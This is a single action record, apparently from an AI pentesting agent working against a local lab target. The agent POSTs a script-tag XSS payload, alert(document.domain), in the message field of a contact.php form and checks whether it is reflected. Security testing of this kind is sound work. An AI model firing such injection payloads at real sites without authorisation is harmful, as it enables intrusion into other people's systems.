# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 提交script标签XSS Payload测试/contact.php

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, timeout 10s","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"keyword":"\u003cscript\u003e","method":"POST","post-params":"name=test\u0026email=test@test.com\u0026message=\u003cscript\u003ealert(document.domain)\u003c/script\u003e","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32812/contact.php"},"human_readable_thought":"提交script标签XSS Payload测试/contact.php","identifier":"contact_xss_script_tag","next_movements":[]}
```

